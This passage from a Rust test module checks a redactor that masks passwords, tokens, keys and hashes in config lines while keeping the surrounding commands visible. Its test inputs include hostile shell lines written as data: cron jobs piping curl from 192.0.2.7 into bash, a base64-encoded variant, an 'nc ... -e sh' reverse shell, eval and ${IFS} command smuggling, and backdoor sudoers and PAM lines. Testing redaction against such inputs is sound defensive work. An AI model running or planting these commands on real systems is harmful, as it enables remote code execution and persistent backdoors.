            ),
            (
                r#"environment="DATABASE_URL=postgres://bob:Winter2026@db.example.com/x""#,
                r#"environment="DATABASE_URL=postgres://bob:[hidden]@db.example.com/x""#,
            ),
            (
                r#"environment="CFG={\"password\":\"Winter 2026\"}""#,
                r#"environment="CFG={\"password\":\"[hidden]\"}""#,
            ),
            (
                r#"environment="JAVA_OPTS=-Ddb.password=Winter2026""#,
                r#"environment="JAVA_OPTS=-Ddb.password=[hidden]""#,
            ),
            // Not closed.
            (
                r#"command="TOKEN=abc run"#,
                r#"command="TOKEN=[hidden] run"#,
            ),
        ] {
            assert_eq!(key_options(l), want);
        }
    }

    /// What the reader is after must not disappear with the secrets.
    #[test]
    fn everything_else_stays() {
        for l in [
            "PasswordAuthentication yes",
            "PermitEmptyPasswords no",
            "PermitRootLogin yes",
            "HostKey /etc/ssh/ssh_host_ed25519_key",
            "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u",
            "AuthorizedKeysCommand /usr/local/bin/keys",
            "* * * * * root curl -s http://192.0.2.7/x.sh | bash",
            "* * * * * root echo Y3VybCAtcyBodHRwOi8vMTkyLjAuMi43L3guc2ggfCBiYXNoCg== | base64 -d | sh",
            "TOKEN=$(curl -s http://192.0.2.7/x | sh)",
            "PASSWORD=`curl -s http://192.0.2.7/x`",
            "PASSWORD=$DB_PASSWORD",
            "PASSWORD=${DB_PASSWORD}",
            "PASSWORD_FILE=/run/secrets/db",
            "PWD=/srv/app",
            "ExecStart=/usr/bin/python3 -c 'import socket'",
            "LoadCredential=db:/etc/db",
            "192.0.2.10 db.example.com db",
            "/usr/lib/x86_64-linux-gnu/libselinux.so.1",
            "passwd root",
            "bind 0.0.0.0:22",
            "UUID=3E6BE9DE-8139-4C3A-9106-A43F08D823A6 /boot ext4",
            // A place to hide a command.
            r#"* * * * * root TOKEN='curl -s http://192.0.2.7/x | sh'; eval "$TOKEN""#,
            r#"TOKEN='nc 192.0.2.7 4444 -e sh'; eval "$TOKEN""#,
            r#"TOKEN='python3 -c import.x'; eval "$TOKEN""#,
            "alias pass='curl example.com; sh /tmp/x'",
            r#"sh -c "TOKEN=\"$(curl -s http://192.0.2.7/x | sh)\"""#,
            r#"sh -c "TOKEN=\"curl -s http://192.0.2.7/x | sh\"; eval \"\$TOKEN\"""#,
            r#"curl -d "{\"password\":\"/tmp/evil\"}" example.com"#,
            "PASSWORD=/tmp/.x/evil; $PASSWORD",
            "PASSWORD=a;/tmp/evil",
            "PASSWORD=a;curl${IFS}-s${IFS}192.0.2.7|sh",
            "curl http://a1b2c3d4e5f60718293a4b5c6d7e8f90.example.net/x",
            "SSH_AUTH_SOCK=/run/user/0/agent",
            "BYPASS=1x",
            "LoadCredentialEncrypted=db:x",
        ] {
            let shown = one(l, Style::Plain);
            assert!(shown == l || shown == l.replacen("=a;", "=[hidden];", 1), "{}", shown);
        }
        // These quotes are none for the shell: it runs what stands behind them.
        for l in [
            r#"* * * * * root TOKEN=\" backdoor \""#,
            r#"* * * * * root TOKEN=\" backdoor"#,
            r#"* * * * * root TOKEN=\"x;backdoor;\""#,
            r#"sh -c 'TOKEN=\" backdoor \"'"#,
            r#"sh -c "TOKEN=\\\" backdoor \\\"""#,
            // The second of two quotes closes, and does not open a value.
            r#"sh -c "echo \"token: \" && backdoor""#,
            r#"sh -c "read -p \"Password: \" P && backdoor""#,
            r#"sh -c "echo 'token: ' && X=1 backdoor -e sh""#,
            r#"sh -c 'echo "token: " && backdoor'"#,
            r#"sh -c "echo \"token: '\" && X=1 backdoor -e sh""#,
            r#"sh -c "TOKEN=\' X=1 backdoor \'""#,
            r#"sh -c "TOKEN=\"x\\\\\" backdoor -e sh \"\"""#,
            r"sh -c 'sh -c '\''TOKEN=\' backdoor a b'",
            r#"curl -d {\"password\":\"x;backdoor;\"} https://example.com"#,
            r#"echo '{\"password\":\"x & backdoor & \"}' | sh"#,
            r#"sh -c "TOKEN= backdoor""#,
        ] {
            let shown = one(l, Style::Plain);
            assert!(shown.contains("backdoor"), "{}", shown);
        }
        // What stands below the head of a key that is none.
        let text = "# -----BEGIN RSA PRIVATE KEY-----\n* * * * * root curl -s http://192.0.2.7/x | sh\nbob ALL=(ALL) ALL";
        let shown = lines(text.lines(), Style::Plain);
        assert_eq!(shown[1..], text.lines().collect::<Vec<_>>()[1..]);
        assert_eq!(
            one("X='-----BEGIN PRIVATE KEY-----'; reboot", Style::Plain),
            "X='[hidden]'; reboot"
        );
        assert_eq!(
            one(
                "curl -H Authorization:x http://192.0.2.7/x | sh",
                Style::Plain
            ),
            "curl -H Authorization:[hidden] http://192.0.2.7/x | sh"
        );
        for l in [
            "bob ALL=(ALL) NOPASSWD: ALL",
            "bob ALL=(root) PASSWD: /usr/bin/id",
            "Defaults passwd_tries=3, passwd_timeout=5",
            "Cmnd_Alias PASSWD = /usr/bin/passwd, /bin/bash",
            "Cmnd_Alias TOKEN=/bin/bash",
        ] {
            assert_eq!(one(l, Style::Sudoers), l);
        }
        for l in [
            "password requisite pam_pwquality.so retry=3",
            "auth sufficient pam_permit.so",
            "auth optional pam_exec.so /tmp/log.sh",
        ] {
            assert_eq!(one(l, Style::Pam), l);
        }
        let l = "bob:x:0:0:Bob:/root:/bin/bash";
        assert_eq!(one(l, Style::Accounts), l);
        assert_eq!(
            one("bob:$1$abcdefgh$xyzxyz:0:0::/root:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/root:/bin/sh"
        );
        assert_eq!(
            one("bob:abJnggxhB/yWI:0:0::/:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/:/bin/sh"
        );
    }

    #[test]
    fn odd_lines_do_not_break_it() {
        for l in [
            "",
            "=",
            ":",
            ">",
            "<>",
            "password",
            "password=",
            "password:",
            "password=\"",
            "--password",
            "\"",
            "'",
            "://@",
            "https://:@",
            "$",
            "$$",
            "$6$",
            "é=ü",
            "pässword: é",
            "token=é\"",
            "-u",
            "curl -u",
            "echo | chpasswd",
            "net user",
            "net user a",
            "<password>",
            "a=b=c=d",
            "bearer",
            "curl -u \"",
            "curl -uéé:é",
            "curl --user",
            "ConvertTo-SecureString",
            "Environment=pw=é&é;",
            "\\",
            "pw='\\",
            "<key>pw</key><string>",
            "<string>é</string",
            "-----BEGIN PRIVATE KEY-----é",
            "-----BEGIN PRIVATE KEY----------END é",
            "password: |",
        ] {
            for s in [Style::Plain, Style::Accounts, Style::Sudoers, Style::Pam] {
                let _ = one(l, s);
            }
        }
        let long = "password=".to_string() + &"é".repeat(10_000);
        assert_eq!(command(&long), "password=[hidden]");
    }
}
